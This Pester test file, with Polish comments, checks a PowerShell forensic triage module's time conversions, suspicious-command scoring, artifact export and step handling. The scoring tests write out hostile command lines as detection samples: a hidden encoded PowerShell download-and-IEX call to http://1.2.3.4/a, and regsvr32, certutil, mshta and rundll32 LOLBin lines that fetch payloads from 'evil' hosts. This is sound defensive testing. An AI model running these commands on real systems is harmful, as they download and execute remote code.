BeforeAll {
    . (Join-Path $PSScriptRoot 'TestHelpers.ps1')
    Import-Module $script:ModuleManifest -Force
}

Describe 'Konwersje czasu' {
    It 'ConvertFrom-FileTime zwraca ISO-8601 UTC, a dla 0 i smieci $null' {
        InModuleScope ForensicTriage {
            $ft = [DateTime]::new(2026, 5, 1, 12, 0, 0, [DateTimeKind]::Utc).ToFileTimeUtc()
            ConvertFrom-FileTime $ft | Should -Be '2026-05-01T12:00:00.0000000Z'
            ConvertFrom-FileTime 0 | Should -BeNullOrEmpty
            ConvertFrom-FileTime -1 | Should -BeNullOrEmpty
            ConvertFrom-FileTime ([long]::MaxValue) | Should -BeNullOrEmpty
        }
    }

    It 'ConvertFrom-WebKitTime konwertuje mikrosekundy od 1601' {
        InModuleScope ForensicTriage {
            ConvertFrom-WebKitTime ((1767225600 + 11644473600) * 1000000) | Should -Be '2026-01-01T00:00:00.0000000Z'
            ConvertFrom-WebKitTime $null | Should -BeNullOrEmpty
            ConvertFrom-WebKitTime 0 | Should -BeNullOrEmpty
        }
    }

    It 'ConvertTo-IsoUtc zamienia czas lokalny na UTC' {
        InModuleScope ForensicTriage {
            $utc = [DateTime]::new(2026, 7, 1, 8, 0, 0, [DateTimeKind]::Utc)
            ConvertTo-IsoUtc $utc.ToLocalTime() | Should -Be '2026-07-01T08:00:00.0000000Z'
            ConvertTo-IsoUtc ([DateTime]::MinValue) | Should -BeNullOrEmpty
        }
    }
}

Describe 'Measure-SuspiciousCommand' {
    It 'zwykle polecenie systemowe ma poziom Info' {
        $r = Measure-SuspiciousCommand -CommandLine '%windir%\system32\defrag.exe -c -h -o'
        $r.Level | Should -Be 'Info'
        $r.Score | Should -Be 0
    }

    It 'zakodowany PowerShell pobierajacy dane z sieci to High' {
        $r = Measure-SuspiciousCommand -CommandLine 'powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIA== ; IEX (New-Object Net.WebClient).DownloadString("http://1.2.3.4/a")'
        $r.Level | Should -Be 'High'
        $r.Score | Should -Be 100
        $r.Reasons.Count | Should -BeGreaterThan 3
    }

    It 'rozpoznaje LOLBiny: <Cmd>' -TestCases @(
        @{ Cmd = 'regsvr32 /s /n /u /i:http://evil/x.sct scrobj.dll'; Reason = 'Squiblydoo' }
        @{ Cmd = 'certutil.exe -urlcache -split -f http://evil/x.exe x.exe'; Reason = 'certutil' }
        @{ Cmd = 'mshta.exe vbscript:Execute("...")'; Reason = 'mshta' }
        @{ Cmd = 'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication"'; Reason = 'rundll32 z JavaScript' }
    ) {
        $r = Measure-SuspiciousCommand -CommandLine $Cmd
        ($r.Reasons -join ' ') | Should -Match $Reason
        $r.Level | Should -Not -Be 'Info'
    }

    It 'dodaje punkty i powody przekazane z zewnatrz' {
        $r = Measure-SuspiciousCommand -CommandLine '' -BaseScore 45 -BaseReasons @('Ukryte zadanie')
        $r.Score | Should -Be 45
        $r.Level | Should -Be 'Medium'
        $r.Reasons | Should -Be @('Ukryte zadanie')
    }
}

Describe 'Export-TriageArtifact' {
    It 'zapisuje pusta kolekcje jako [] i pusty CSV' {
        InModuleScope ForensicTriage -Parameters @{ Dir = $TestDrive } {
            Export-TriageArtifact -Name 'empty_set' -InputObject @() -Directory $Dir
            [System.IO.File]::ReadAllText((Join-Path $Dir 'empty_set.json')) | Should -Be '[]'
            Test-Path (Join-Path $Dir 'empty_set.csv') | Should -BeTrue
        }
    }

    It 'zapisuje pojedynczy obiekt jako tablice JSON i splaszcza tablice w CSV' {
        InModuleScope ForensicTriage -Parameters @{ Dir = $TestDrive } {
            $obj = [pscustomobject]@{ Name = 'x'; List = @('a', 'b'); Nested = [pscustomobject]@{ K = 1 } }
            Export-TriageArtifact -Name 'single' -InputObject @($obj) -Directory $Dir

            $json = [System.IO.File]::ReadAllText((Join-Path $Dir 'single.json'))
            $json.TrimStart() | Should -BeLike '`[*'
            $csv = Import-Csv (Join-Path $Dir 'single.csv')
            $csv.List | Should -Be 'a; b'
            $csv.Nested | Should -Be '{"K":1}'
        }
    }

    It 'odrzuca niebezpieczna nazwe artefaktu' {
        InModuleScope ForensicTriage -Parameters @{ Dir = $TestDrive } {
            { Export-TriageArtifact -Name '../evil' -InputObject @() -Directory $Dir } | Should -Throw
        }
    }
}

Describe 'Invoke-TriageStep' {
    BeforeAll {
        Mock -ModuleName ForensicTriage Write-Host {}
    }

    It 'zwraca Success i liczbe rekordow' {
        $r = InModuleScope ForensicTriage { Invoke-TriageStep -Name 'T' -ScriptBlock { 42 } }
        $r.Status | Should -Be 'Success'
        $r.Records | Should -Be 42
    }

    It 'zamienia ostrzezenia na status Partial' {
        $r = InModuleScope ForensicTriage { Invoke-TriageStep -Name 'T' -ScriptBlock { Write-Warning 'brak dostepu'; 5 } }
        $r.Status | Should -Be 'Partial'
        $r.Warnings | Should -Be @('brak dostepu')
        $r.Records | Should -Be 5
    }

    It 'lapie wyjatek i zwraca Failed zamiast przerywac zbieranie' {
        $r = InModuleScope ForensicTriage { Invoke-TriageStep -Name 'T' -ScriptBlock { throw 'awaria' } }
        $r.Status | Should -Be 'Failed'
        $r.Error | Should -Be 'awaria'
    }

    It 'traktuje blad nieterminujacy jako przerwanie kroku' {
        $r = InModuleScope ForensicTriage { Invoke-TriageStep -Name 'T' -ScriptBlock { Get-Item -LiteralPath '/nie/ma/takiej/sciezki'; 1 } }
        $r.Status | Should -Be 'Failed'
    }

    It 'pomija krok z podanym powodem' {
        $r = InModuleScope ForensicTriage { Invoke-TriageStep -Name 'T' -ScriptBlock { 1 } -SkipReason 'nie Windows' }
        $r.Status | Should -Be 'Skipped'
        $r.Records | Should -Be 0
    }
}
